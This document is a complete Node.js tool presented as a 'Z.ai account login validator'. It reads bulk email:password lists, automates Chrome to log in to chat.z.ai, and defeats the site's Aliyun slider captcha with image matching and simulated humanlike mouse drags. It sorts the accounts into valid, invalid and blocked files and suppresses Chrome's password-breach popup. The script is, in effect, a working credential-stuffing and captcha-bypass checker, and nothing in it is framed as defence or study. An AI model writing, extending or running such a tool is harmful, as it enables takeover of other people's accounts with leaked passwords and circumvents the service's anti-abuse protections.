#!/usr/bin/env node
// ============================================================================
//  Z.ai account login validator — single-file interactive tool
//  Needs: Node 22+, Chrome running with remote debugging on 127.0.0.1:9222.
//  Files (written in the current directory): valid.txt, invalid.txt,
//  blocked.txt, other.txt  (format: email:password ... status)
// ============================================================================
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import readline from 'node:readline';
import { execFileSync } from 'node:child_process';

const A = 0.003549, B = 0.0773;                 // piece-left = A*H^2 + B*H  (slider handle offset H)
const CDP = 'http://127.0.0.1:9222';
const DISP = process.env.DISPLAY || (() => { try { const xs = fs.readdirSync('/tmp/.X11-unix').filter(f => /^X\d+$/.test(f)).sort((a, b) => +a.slice(1) - +b.slice(1)); if (xs.length) return ':' + xs[0].slice(1); } catch {} return ':0'; })();
const DIR = process.cwd();
const F = {
  valid: path.join(DIR, 'valid.txt'), invalid: path.join(DIR, 'invalid.txt'),
  blocked: path.join(DIR, 'blocked.txt'), other: path.join(DIR, 'other.txt'),
  accounts: path.join(DIR, 'accounts.txt'),
};
const sleep = ms => new Promise(r => setTimeout(r, ms));
const T0 = Date.now();
const ts = () => ((Date.now() - T0) / 1000).toFixed(1) + 's';
const jparse = v => { try { return v ? JSON.parse(v) : null; } catch { return null; } };
const readLines = f => { try { return fs.readFileSync(f, 'utf8').split('\n').filter(Boolean); } catch { return []; } };
const appendLine = (f, l) => { try { fs.appendFileSync(f, l + '\n'); } catch {} };
// Pull "email:password" pairs out of any bulk-pasted text: one per line, CRLF/CR,
// or crammed onto one line (space/comma/semicolon separated, even newlines lost).
const ACC_RE = /([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}):([^\s]+?)(?=\s*[,;]?\s*[A-Za-z][A-Za-z0-9._%+-]*@[A-Za-z0-9.-]+\.[A-Za-z]{2,}:|\s|$)/g;
function parseAccounts(text) {
  const out = [], seen = new Set();
  const add = (email, pass) => {
    email = email.trim(); pass = pass.trim().replace(/[,;]+$/, '');
    if (!email || !pass) return;
    const k = email + ':' + pass;
    if (!seen.has(k)) { seen.add(k); out.push(k); }
  };
  for (const raw of String(text).split(/\r\n|\r|\n/)) {
    const line = raw.trim();
    if (!line || line.startsWith('#')) continue;
    const m = [...line.matchAll(ACC_RE)];
    if (m.length) { for (const x of m) add(x[1], x[2]); continue; }
    const i = line.indexOf(':'); // fallback: keep old "anything:anything" behaviour
    if (i > 0) add(line.slice(0, i), line.slice(i + 1));
  }
  return out;
}
const DBG = !!process.env.DEBUG_LT; const dbg = (...a) => { if (DBG) console.error('[dbg ' + ((Date.now()-T0)/1000).toFixed(1) + 's]', ...a); };
const C = { W: '\x1b[32m', R: '\x1b[31m', Y: '\x1b[33m', B: '\x1b[1m', D: '\x1b[2m', X: '\x1b[0m' };

// best-effort: press Enter in Chrome's window to dismiss its password-breach popup
function pressEnter() {
  try {
    if (process.platform === 'win32') {
      const ps = 'Add-Type -AssemblyName System.Windows.Forms; ' +
        '$p = Get-Process chrome -ErrorAction SilentlyContinue | Where-Object { $_.MainWindowTitle } | Select-Object -First 1; ' +
        'if ($p) { (New-Object -ComObject WScript.Shell).AppActivate($p.Id) | Out-Null; Start-Sleep -Milliseconds 250; [System.Windows.Forms.SendKeys]::SendWait("{ENTER}") }';
      execFileSync('powershell', ['-NoProfile', '-NonInteractive', '-Command', ps], { timeout: 5000, windowsHide: true });
    } else if (process.platform === 'darwin') {
      execFileSync('osascript', ['-e', 'tell application "System Events" to key code 36'], { timeout: 3000 });
    } else {
      execFileSync('xdotool', ['key', 'Return'], { env: { ...process.env, DISPLAY: DISP }, timeout: 3000 });
    }
  } catch {}
}

// ── PNG decode (8-bit RGB / RGBA, non-interlaced) ───────────────────────────
function decodePNG(buf) {
  if (buf.readUInt32BE(0) !== 0x89504e47) throw new Error('not a PNG');
  let pos = 8, width = 0, height = 0, depth = 0, ctype = 0, interlace = 0;
  const idat = [];
  while (pos + 8 <= buf.length) {
    const len = buf.readUInt32BE(pos), type = buf.toString('ascii', pos + 4, pos + 8);
    const data = buf.subarray(pos + 8, pos + 8 + len); pos += 12 + len;
    if (type === 'IHDR') { width = data.readUInt32BE(0); height = data.readUInt32BE(4); depth = data[8]; ctype = data[9]; interlace = data[12]; }
    else if (type === 'IDAT') idat.push(data);
    else if (type === 'IEND') break;
  }
  if (depth !== 8 || interlace) throw new Error('unsupported PNG (depth/interlace)');
  const ch = ctype === 6 ? 4 : ctype === 2 ? 3 : ctype === 0 ? 1 : ctype === 4 ? 2 : 0;
  if (!ch) throw new Error('unsupported PNG color type ' + ctype);
  const raw = zlib.inflateSync(Buffer.concat(idat));
  const stride = width * ch, out = Buffer.alloc(height * stride);
  let prev = Buffer.alloc(stride), p = 0;
  for (let y = 0; y < height; y++) {
    const filter = raw[p++], line = raw.subarray(p, p + stride); p += stride;
    const cur = out.subarray(y * stride, (y + 1) * stride);
    for (let x = 0; x < stride; x++) {
      const a = x >= ch ? cur[x - ch] : 0, b = prev[x], c = x >= ch ? prev[x - ch] : 0;
      let v = line[x];
      if (filter === 1) v = (v + a) & 255;
      else if (filter === 2) v = (v + b) & 255;
      else if (filter === 3) v = (v + ((a + b) >> 1)) & 255;
      else if (filter === 4) { const pa = Math.abs(b - c), pb = Math.abs(a - c), pc = Math.abs(a + b - 2 * c); v = (v + (pa <= pb && pa <= pc ? a : pb <= pc ? b : c)) & 255; }
      cur[x] = v;
    }
    prev = cur;
  }
  return { w: width, h: height, ch, data: out };
}

// ── alignment analyzer: find piece dx (boundary continuity) ─────────────────
function findDx(bg, pc) {
  const W = bg.w, H = bg.h, sw = pc.w, alpha = (x, y) => pc.data[(y * sw + x) * 4 + 3];
  const pairs = [];
  for (let y = 0; y < H; y++) for (let x = 0; x < sw; x++) {
    if (alpha(x, y) <= 128) continue;
    if (x + 1 < sw && alpha(x + 1, y) <= 128) pairs.push([y, x, 0, 1]);
    if (x - 1 >= 0 && alpha(x - 1, y) <= 128) pairs.push([y, x, 0, -1]);
    if (y + 1 < H && alpha(x, y + 1) <= 128) pairs.push([y, x, 1, 0]);
    if (y - 1 >= 0 && alpha(x, y - 1) <= 128) pairs.push([y, x, -1, 0]);
  }
  const scores = new Float64Array(W - sw + 1);
  for (let dx = 0; dx <= W - sw; dx++) {
    let sum = 0;
    for (let k = 0; k < pairs.length; k++) {
      const y = pairs[k][0], x = pairs[k][1], dy = pairs[k][2], dxn = pairs[k][3];
      const pi = (y * sw + x) * 4, bi = ((y + dy) * W + (x + dxn + dx)) * 3;
      sum += Math.abs(pc.data[pi] - bg.data[bi]) + Math.abs(pc.data[pi + 1] - bg.data[bi + 1]) + Math.abs(pc.data[pi + 2] - bg.data[bi + 2]);
    }
    scores[dx] = sum / (pairs.length * 3);
  }
  const order = [...scores.keys()].sort((a, b) => scores[a] - scores[b]);
  return { dx: order[0], margin: +(scores[order[1]] / Math.max(scores[order[0]], 1e-9)).toFixed(2), top: order.slice(0, 4) };
}
async function loadImg(src) {
  let buf;
  if (src.startsWith('data:')) buf = Buffer.from(src.split(',')[1], 'base64');
  else if (/^https?:/.test(src)) { try { buf = Buffer.from(await (await fetch(src, { signal: AbortSignal.timeout(8000) })).arrayBuffer()); } catch { buf = execFileSync('curl', ['-s', '--max-time', '20', src], { maxBuffer: 30e6 }); } }
  else throw new Error('bad image src');
  const img = decodePNG(buf); img.png = buf; return img;
}

// ── CDP plumbing ────────────────────────────────────────────────────────────
async function newTab(url) { const r = await fetch(CDP + '/json/new?' + encodeURIComponent(url), { method: 'PUT' }); return r.json(); }
function connect(wsUrl) {
  // stateless CDP: every call = fresh short-lived websocket (immune to wedged sessions)
  const call = (method, params = {}, timeoutMs = 6000) => new Promise(res => {
    let ws, done = false;
    const finish = m => { if (done) return; done = true; try { ws && ws.close(); } catch {} res(m); };
    try { ws = new WebSocket(wsUrl); } catch (e) { return finish({ error: { message: 'ws create failed' } }); }
    const to = setTimeout(() => finish({ error: { message: 'CDP timeout: ' + method } }), timeoutMs);
    ws.onopen = () => { try { ws.send(JSON.stringify({ id: 1, method, params })); } catch (e) { clearTimeout(to); finish({ error: { message: 'ws send failed' } }); } };
    ws.onmessage = ev => { const m = JSON.parse(ev.data); if (m.id === 1) { clearTimeout(to); finish(m); } };
    ws.onerror = () => { clearTimeout(to); finish({ error: { message: 'ws error' } }); };
    ws.onclose = () => { clearTimeout(to); finish({ error: { message: 'ws closed' } }); };
  });
  const send = (method, params = {}) => call(method, params);
  const g = async e => { const m = await call('Runtime.evaluate', { expression: e, returnByValue: true, awaitPromise: true }); return m && m.result && m.result.result ? m.result.result.value : undefined; };
  return { send, g };
}
async function realClick(send, x, y) {
  await send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: x - 25, y: y - 2 }); await sleep(35);
  await send('Input.dispatchMouseEvent', { type: 'mouseMoved', x, y }); await sleep(25);
  await send('Input.dispatchMouseEvent', { type: 'mousePressed', x, y, button: 'left', clickCount: 1 }); await sleep(35);
  await send('Input.dispatchMouseEvent', { type: 'mouseReleased', x, y, button: 'left', clickCount: 1 });
}

// ── captcha solving (drag) ──────────────────────────────────────────────────
async function solveDrag(sess, st) {
  dbg('solveDrag: loading images', st.bg.slice(0,20), st.pc.slice(0,20));
  const bg = await loadImg(st.bg), pc = await loadImg(st.pc);
  dbg('solveDrag: images decoded', bg.w+'x'+bg.h, pc.w+'x'+pc.h);
  const an = findDx(bg, pc);
  dbg('solveDrag: dx', an.dx, 'margin', an.margin);
  const dx = an.dx;
  let tag = '';
  if (process.env.DUMP_CAP) { try { const d = process.env.DUMP_CAP; fs.mkdirSync(d, { recursive: true }); tag = Date.now() + '_' + Math.random().toString(36).slice(2, 7); fs.writeFileSync(path.join(d, tag + '_bg.png'), bg.png); fs.writeFileSync(path.join(d, tag + '_pc.png'), pc.png); } catch {} }
  if (dx > 259) { // unreachable (max piece-left = 260) — refresh image without burning an attempt
    try { await sess.g("(()=>{ const b=document.querySelector('#aliyunCaptcha-btn-refresh'); if(b) b.click(); return 1; })()"); } catch {}
    return { skip: true, dx, piece: 0, err: 0, margin: an.margin };
  }
  const geo = JSON.parse(await sess.g(`(()=>{ const b=document.querySelector('#aliyunCaptcha-sliding-body').getBoundingClientRect(); return JSON.stringify({x:b.x,y:b.y,w:b.width,h:b.height}); })()`));
  const x0 = geo.x, y = geo.y + geo.h / 2 + 0.15;
  const Hstar = (-B + Math.sqrt(B * B + 4 * A * dx)) / (2 * A);
  const Hint = Math.max(0, Math.min(260, Math.round(Hstar)));
  const pressX = x0 + 20;
  for (let w = 0; w < 12; w++) { const hl0 = await sess.g(`(()=>{ const s=document.querySelector('#aliyunCaptcha-sliding-slider'); const b=document.querySelector('#aliyunCaptcha-sliding-body'); if(!s||!b) return -1; return s.getBoundingClientRect().x - b.getBoundingClientRect().x; })()`); if (typeof hl0 === 'number' && hl0 >= -0.5 && hl0 < 1) break; await sleep(150); }
  dbg('solveDrag: geo', JSON.stringify(geo), 'Hint', Hint);
  for (let i = 0; i < 7; i++) { await sess.send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: pressX - 50 + i * 7, y: y - 20 + i * 2.6 }); await sleep(8 + Math.random() * 5); }
  await sess.send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: pressX, y }); await sleep(45);
  await sess.send('Input.dispatchMouseEvent', { type: 'mousePressed', x: pressX, y, button: 'left', clickCount: 1 }); await sleep(35);
  const dur = 700, steps = 44, t0 = Date.now();
  for (let s = 1; s <= steps; s++) {
    const u = s / steps, e = u < 0.5 ? 2 * u * u : 1 - Math.pow(-2 * u + 2, 2) / 2;
    const H = Hint * e, jx = (Math.random() * 1.2 - 0.6) * (s < steps ? 1 : 0), jy = Math.sin(u * Math.PI * 2.0) * 0.8 + (Math.random() * 0.5 - 0.25);
    await sess.send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: x0 + 20 + H + 0.3 + jx, y: y + jy, button: 'left', buttons: 1 });
    const wait = t0 + dur * u - Date.now(); if (wait > 0) await sleep(wait);
  }
  await sess.send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: x0 + 20 + Hint + 0.3, y, button: 'left', buttons: 1 });
  await sleep(15);
  dbg('solveDrag: drag loop done');
  let hl = Hint, piece = 0;
  try { const r = JSON.parse(await sess.g(`(()=>{ const p=document.querySelector('#aliyunCaptcha-puzzle'); const s=document.querySelector('#aliyunCaptcha-sliding-slider'); const bb=document.querySelector('#aliyunCaptcha-sliding-body').getBoundingClientRect(); return JSON.stringify({piece:parseFloat(p.style.left||0), hl: s.getBoundingClientRect().x - bb.x}); })()`)); hl = r.hl; piece = r.piece; } catch {}
  await sess.send('Input.dispatchMouseEvent', { type: 'mouseReleased', x: x0 + 20 + hl + 0.3, y, button: 'left', clickCount: 1 });
  dbg('solveDrag: released', hl, piece);
  return { dx, piece, err: piece - dx, margin: an.margin, tag };
}

// ── validate one account ────────────────────────────────────────────────────
async function validateAccount(sess, email, pass) {
  for (let t = 0; t < 3; t++) { const r = await validateAccountInner(sess, email, pass); if (!r.broken) return r; console.log(`${C.Y}  page error ("Something went wrong") — reloading & retrying account${C.X}`); await sleep(1500); }
  return { kind: 'OTHER', code: 'PAGE-ERROR', note: '', secs: '0' };
}
async function validateAccountInner(sess, email, pass) {
  const t1 = Date.now();
  console.log(`${C.B}[${ts()}] === ${email}${C.X}`);
  await sess.send('Network.clearBrowserCookies');
  await sess.send('Page.navigate', { url: 'https://chat.z.ai/auth?redirect=%2F' });
  for (let i = 0; i < 60; i++) { await sleep(150); if ((await sess.g(`(document.readyState==='complete'&&/continue with/i.test(document.body.innerText))?'y':'n'`)) === 'y') break; }
  await sess.g(`(()=>{const b=[...document.querySelectorAll('button,a,div[role=button]')].find(e=>/continue with email/i.test(e.innerText||'')); b&&b.click();})()`);
  for (let i = 0; i < 30; i++) { await sleep(120); if (await sess.g(`!!document.querySelector('input[type=email]')`)) break; }
  await sess.g(`(()=>{ const es=document.querySelector('input[type=email]'); const ps=document.querySelector('input[type=password]'); const set=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set; set.call(es, ${JSON.stringify(email)}); es.dispatchEvent(new Event('input',{bubbles:true})); set.call(ps, ${JSON.stringify(pass)}); ps.dispatchEvent(new Event('input',{bubbles:true})); return 1; })()`);
  await sleep(150);
  // click the verification bar
  let box = null;
  for (let i = 0; i < 25 && !box; i++) { await sleep(120); const s = await sess.g(`(()=>{const w=document.querySelector('#aliyunCaptcha-window-float'); if(w&&w.offsetParent) return 'open'; const b=document.querySelector('#aliyunCaptcha-captcha-body'); if(!b) return ''; const r=b.getBoundingClientRect(); return JSON.stringify({x:r.x+r.width/2,y:r.y+r.height/2});})()`); if (s === 'open') { box = 'open'; break; } if (s) box = jparse(s); }
  if (box !== 'open' && box) await realClick(sess.send, box.x, box.y);
  // captcha loop until Verification Passed
  const capA = async () => { const v = jparse(await sess.g(`(()=>{ const w=document.querySelector('#aliyunCaptcha-window-float'); const img=document.querySelector('#aliyunCaptcha-img'); const p=document.querySelector('#aliyunCaptcha-puzzle'); return JSON.stringify({vis:!!(w&&w.offsetParent), bg: img?img.src:'', pc: p?p.src:'', ok: !!(img&&img.complete&&img.naturalWidth>=100&&p&&p.complete&&p.naturalWidth>=4)}); })()`)); return v; };
  let lastBg = '', passed = false;
  for (let attempt = 1; attempt <= 40 && !passed; attempt++) {
    let st = null;
    for (let i = 0; i < 50; i++) { await sleep(120); const j = await capA(); if (j && j.vis && j.ok && j.bg !== lastBg) { st = j; break; } }
    if (!st) { lastBg = '';
      const bn = await sess.g("/Verification Passed/i.test(document.body.innerText)");
      if (bn) { console.log(`${C.D}  captcha#${attempt}: -> T001 (late-detected)${C.X}`); passed = true; break; }
      const wrong = await sess.g("/Something went wrong/i.test(document.body.innerText)");
      if (wrong) return { kind: 'OTHER', code: 'PAGE-ERROR', broken: true };
      if (attempt <= 3) { const rb = jparse(await sess.g(`(()=>{ const b=document.querySelector('#aliyunCaptcha-captcha-body'); if(!b) return ''; const r=b.getBoundingClientRect(); if(!r.width) return ''; return JSON.stringify({x:r.x+r.width/2,y:r.y+r.height/2}); })()`)); if (rb) await realClick(sess.send, rb.x, rb.y); }
      continue; }
    lastBg = st.bg;
    dbg('attempt', attempt, 'got image');
    await sess.g("(()=>{ document.querySelectorAll('[class*=toast], [role=alert], [class*=notif]').forEach(e=>{ try{e.setAttribute('data-stale','1');}catch{} }); return 1; })()");
    const r = await solveDrag(sess, st);
    if (!r.skip && r.dx > 3 && r.piece < 1) { lastBg = ''; attempt--; await sleep(700); console.log(`${C.D}  (drag did not engage on dx=${r.dx} — retrying same image)${C.X}`); continue; }
    if (r.skip) { lastBg = st.bg; console.log(`${C.D}  captcha#${attempt}: dx=${r.dx} unreachable — refreshed${C.X}`); continue; }
    let v = { passed: false, failed: false, changed: false };
    dbg('verdict poll start');
    for (let i = 0; i < 40; i++) { await sleep(150); const s = jparse(await sess.g(`(()=>{ const body=document.body.innerText; const sl=document.querySelector('#aliyunCaptcha-sliding-slider'); const img=document.querySelector('#aliyunCaptcha-img'); const cls=sl?String(sl.className).split(' '):[]; const toast=[...document.querySelectorAll('[class*=toast], [role=alert], [class*=notif]')].filter(e=>!e.hasAttribute('data-stale')).map(e=>e.innerText.trim()).filter(Boolean).join(' | ').slice(0,60); return JSON.stringify({passed: /Verification Passed/i.test(body) || cls.indexOf('ok')>=0, failed: cls.indexOf('fail')>=0 || /Verification failed|Please try again/i.test(toast||''), changed: !!img && img.src !== ${JSON.stringify(st.bg)}}); })()`)); if (s) { v = s; if (v.passed || v.failed || (v.changed && i >= 4)) break; } }
    dbg('verdict poll end', JSON.stringify(v));
    const ok = v.passed && !v.changed;
    console.log(`${C.D}  captcha#${attempt}: dx=${r.dx} P=${r.piece.toFixed(2)} err=${r.err.toFixed(2)} -> ${ok ? 'T001' : (v.failed || v.changed) ? 'F015' : '?'}${C.X}`);
    if (process.env.DUMP_CAP) { try { fs.appendFileSync(path.join(process.env.DUMP_CAP, 'log.jsonl'), JSON.stringify({ tag: r.tag, dx: r.dx, piece: +r.piece.toFixed(2), err: +r.err.toFixed(2), margin: r.margin, passed: ok, failed: !ok && (v.failed || v.changed) }) + '\n'); } catch {} }
    if (ok) passed = true;
  }
  if (!passed) return { kind: 'OTHER', code: 'CAPTCHA-FAILED', note: '', secs: ((Date.now() - t1) / 1000).toFixed(1) };
  dbg('captcha passed -> installing shim');
  // Sign In + result detector
  await sess.g("(()=>{ if(!window.__net){ window.__net=[]; const of=window.fetch.bind(window); window.fetch=async function(){ const a=arguments; const r=await of.apply(null,a); try{ const c=r.clone(); c.text().then(function(t){ try{ window.__net.push({u:String(a[0]).slice(0,110), s:r.status, b:String(t).slice(0,260)}); }catch(e){} }); }catch(e){} return r; }; } return 1; })()");
  await sleep(200);
  const sb = await sess.g(`(()=>{ const b=[...document.querySelectorAll('button')].find(e=>/^sign in$/i.test((e.innerText||'').trim())); if(!b) return ''; const r=b.getBoundingClientRect(); return JSON.stringify({x:r.x+r.width/2,y:r.y+r.height/2}); })()`);
  if (sb) { const p = jparse(sb); await realClick(sess.send, p.x, p.y); }
  let res = null;
  for (let i = 0; i < 60 && !res; i++) {
    await sleep(150);
    const st = jparse(await sess.g("JSON.stringify({path: location.pathname, ok: location.pathname==='/' && /New chat|Create anything/i.test(document.body.innerText), net: (window.__net||[]).filter(function(x){ return String(x.u).indexOf('auths/signin') >= 0; }).map(function(x){ return {s:x.s, b:x.b}; })})"));
    if (!st) continue;
    if (st.ok) { res = { kind: 'VALID' }; break; }
    const sn = st.net && st.net[0];
    if (sn && sn.s >= 400) {
      let code = '', msg = '', extra = '';
      try { const d = JSON.parse(sn.b), dd = d.detail || {}; code = dd.code || ''; msg = dd.message || dd.msg || ''; if (dd.unblock_timestamp) extra = ' unblock=' + new Date(dd.unblock_timestamp).toISOString().slice(0, 10); } catch {}
      res = code === 'INVALID_CREDENTIALS' ? { kind: 'INVALID', code, msg } : code === 'USER_BLOCKED' ? { kind: 'BLOCKED', code, msg, extra } : { kind: 'OTHER', code, msg, note: 'HTTP ' + sn.s };
    }
  }
  if (!res) res = { kind: 'OTHER', code: 'NO-REPLY', note: '' };
  res.secs = ((Date.now() - t1) / 1000).toFixed(1);
  return res;
}

// ── debug hook: TEST_DX=bg.png,piece.png node logintool.mjs  → prints findDx JSON
if (process.env.TEST_DX) {
  const [bgp, pcp] = process.env.TEST_DX.split(',');
  const r = findDx(decodePNG(fs.readFileSync(bgp)), decodePNG(fs.readFileSync(pcp)));
  console.log(JSON.stringify(r)); process.exit(0);
}

// single-instance guard: two copies would fight over the same Chrome cookies/tabs
const LOCK = path.join(os.tmpdir(), 'logintool.lock');
try { const p = parseInt(fs.readFileSync(LOCK, 'utf8')); if (p && p !== process.pid) { try { process.kill(p, 0); console.log(`Another logintool is already running (pid ${p}). Close that terminal first.`); process.exit(1); } catch {} } } catch {}
fs.mkdirSync(path.dirname(LOCK), { recursive: true });
fs.writeFileSync(LOCK, String(process.pid));
process.on('exit', () => { try { if (parseInt(fs.readFileSync(LOCK, 'utf8')) === process.pid) fs.unlinkSync(LOCK); } catch {} });

// ── main interactive loop ───────────────────────────────────────────────────
const rl = readline.createInterface({ input: process.stdin, output: process.stdout, terminal: !!process.stdin.isTTY });
let rlClosed = false, busy = 0;
const lineQ = [], lineWaiters = [];
rl.on('line', l => { const w = lineWaiters.shift(); if (w) w(l); else lineQ.push(l); });
rl.on('close', () => { rlClosed = true; while (lineWaiters.length) lineWaiters.shift()(''); setImmediate(() => { if (!busy) process.exit(0); }); });
const ask = q => {
  process.stdout.write(q);
  if (lineQ.length) return Promise.resolve(lineQ.shift());
  if (rlClosed) return Promise.resolve('');
  return new Promise(r => lineWaiters.push(r));
};

function statusLine() {
  return `valid: ${readLines(F.valid).length}  invalid: ${readLines(F.invalid).length}  blocked: ${readLines(F.blocked).length}  other: ${readLines(F.other).length}`;
}
async function showFile(label, f) {
  const L = readLines(f);
  console.log(`\n${C.B}${label}${C.X} (${L.length})`);
  if (!L.length) console.log('  (empty)'); else L.slice(-30).forEach(l => console.log('  ' + l));
}
async function runBatch(lines) {
  busy++;
  try { return await runBatchInner(lines); } finally { busy--; }
}
async function runBatchInner(lines) {
  const accs = parseAccounts(Array.isArray(lines) ? lines.join('\n') : String(lines)).map(l => { const i = l.indexOf(':'); return { email: l.slice(0, i).trim(), pass: l.slice(i + 1) }; });
  if (!accs.length) { console.log('  no valid "email:password" lines.'); return; }
  const validSet = new Set(readLines(F.valid).map(l => l.split(':')[0]));
  let sess, tab;
  try {
    tab = await newTab('about:blank');
    sess = await connect(tab.webSocketDebuggerUrl);
    await sess.send('Network.enable'); await sess.send('Page.enable');
    await sess.send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 860, deviceScaleFactor: 1, mobile: false });
  } catch (e) { console.log(`${C.R}  cannot reach Chrome CDP at ${CDP} — is the browser running? (${e.message})${C.X}`); return; }
  const tally = { VALID: 0, INVALID: 0, BLOCKED: 0, OTHER: 0, SKIP: 0 };
  for (const acc of accs) {
    if (validSet.has(acc.email)) { console.log(`${C.D}[${ts()}] === ${acc.email} — already valid, skip${C.X}`); tally.SKIP++; continue; }
    const res = await validateAccount(sess, acc.email, acc.pass);
    if (res.kind === 'VALID') { appendLine(F.valid, `${acc.email}:${acc.pass}`); validSet.add(acc.email); console.log(`${C.W}  => VALID ✔  (${res.secs}s) → valid.txt${C.X}`); }
    else if (res.kind === 'INVALID') { appendLine(F.invalid, `${acc.email}:${acc.pass} INVALID_CREDENTIALS`); console.log(`${C.Y}  => INVALID (${res.code})${res.msg ? ' "' + res.msg + '"' : ''}  (${res.secs}s) → invalid.txt${C.X}`); }
    else if (res.kind === 'BLOCKED') { appendLine(F.blocked, `${acc.email}:${acc.pass} USER_BLOCKED${res.extra || ''}`); console.log(`${C.R}  => BLOCKED (${res.code})${res.extra || ''}  (${res.secs}s) → blocked.txt${C.X}`); }
    else { appendLine(F.other, `${acc.email}:${acc.pass} ${res.code || ''}${res.note ? ' ' + res.note : ''}`); console.log(`${C.Y}  => OTHER (${res.code || '?'}) ${res.note || ''}  (${res.secs}s) → other.txt${C.X}`); }
    tally[res.kind]++;
    await sleep(250);
    pressEnter(); // dismiss Chrome's password breach popup
    await sleep(200);
  }
  try { await fetch(CDP + '/json/close/' + tab.id); } catch {}
  console.log(`\n${C.B}batch done:${C.X} valid +${tally.VALID}  invalid ${tally.INVALID}  blocked ${tally.BLOCKED}  other ${tally.OTHER}  skipped ${tally.SKIP}   |  ${statusLine()}`);
}

console.log(`
${C.B}Z.ai account login validator${C.X}  (single-file interactive tool)
  files: valid.txt / invalid.txt / blocked.txt / other.txt  in ${DIR}`);
for (;;) {
  if (rlClosed) break;
  console.log('');
  const ans = (await ask(`[1] Validate accounts   [2] Paste accounts -> accounts.txt   [3] Show valid.txt   [4] Show all lists   [0] Exit\n${statusLine()}\n> `)).trim();
  if (ans === '1') {
    console.log(`\nPaste accounts as  email:password  (bulk paste: one per line or space/comma separated) then an empty line.`);
    console.log(`${C.D}(just hit Enter to use accounts.txt if present)${C.X}`);
    const lines = [];
    for (;;) { const l = (await ask(lines.length ? '' : '> ')).trim(); if (!l) break; lines.push(l); }
    let use = lines;
    if (!use.length && fs.existsSync(F.accounts)) { use = readLines(F.accounts); console.log(`using ${F.accounts} (${use.length} lines)`); }
    if (use.length) await runBatch(use);
    continue;
  }
  if (ans === '2') {
    console.log(`\nBULK PASTE mode: paste ALL accounts at once (email:password), then press Enter on an empty line to save.`);
    console.log(`${C.D}(any layout works — one per line, or space/comma separated; they are APPENDED to accounts.txt, duplicates skipped)${C.X}`);
    const raw = [];
    for (;;) { const l = await ask(raw.length ? '' : '> '); if (!l.trim()) break; raw.push(l); }
    if (!raw.length) { console.log('  nothing pasted.'); continue; }
    const text = raw.join('\n');
    const parsed = parseAccounts(text);
    const existing = new Set(readLines(F.accounts).map(l => l.trim()));
    let added = 0, dup = 0;
    for (const l of parsed) { if (existing.has(l)) { dup++; continue; } existing.add(l); appendLine(F.accounts, l); added++; }
    const bad = raw.join('\n').split(/\r\n|\r|\n/).map(l => l.trim()).filter(l => l && !l.startsWith('#')).length - parsed.length;
    console.log(`  saved ${added} account(s) to ${F.accounts}  (now ${readLines(F.accounts).length} total)` +
      `${dup ? `  — ${dup} duplicate(s) skipped` : ''}${bad > 0 ? `  — ignored ${bad} non-account line(s)` : ''}`);
    continue;
  }
  if (ans === '3') { await showFile('valid.txt', F.valid); continue; }
  if (ans === '4') { await showFile('valid.txt', F.valid); await showFile('invalid.txt', F.invalid); await showFile('blocked.txt', F.blocked); await showFile('other.txt', F.other); continue; }
  if (ans === '0' || ans.toLowerCase() === 'q' || ans.toLowerCase() === 'exit') { console.log('bye'); process.exit(0); }
  console.log('  choose 1, 2, 3, 4 or 0');
}